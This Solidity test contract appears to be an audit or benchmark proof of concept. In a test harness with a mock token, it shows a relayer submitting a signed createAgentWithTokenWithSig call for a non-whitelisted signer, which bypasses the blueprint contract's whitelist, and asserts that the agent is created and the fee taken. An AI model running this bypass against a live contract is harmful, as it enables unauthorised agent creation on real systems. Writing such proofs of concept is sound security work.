// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_201_L05_r1 is ExhibitHarness {
    function _setup() private returns (address signer, bytes memory sig, bytes memory data) {
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        uint256 pk = 0xA11CE;
        signer = vm.addr(pk);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory proposal = "ipfs://proposal";
        string memory url = "app.crestal.network";
        bytes32 pid = keccak256("attacker-project");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);

        data = abi.encodeWithSelector(
            blueprint.createAgentWithTokenWithSig.selector,
            pid,
            proposal,
            address(0),
            url,
            address(mockToken),
            sig
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        (address signer, bytes memory sig, bytes memory data) = _setup();

        // signer is not whitelisted; relayer (attacker) submits on their behalf
        address attacker = makeAddr("relayer");
        _attacker(attacker);
        _attacker(signer);
        _victim(address(this));

        bool ok = _bypass("nonWhitelistedCreatesAgentWithSig", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        // agent was created: signer has a latest deployment request ID
        assertTrue(
            blueprint.getLatestDeploymentRequestID(signer) != bytes32(0), "agent not created for non-whitelisted signer"
        );
        // payment was taken from signer to fee wallet
        assertEq(mockToken.balanceOf(signer), 900e18, "fee not charged");
    }
}
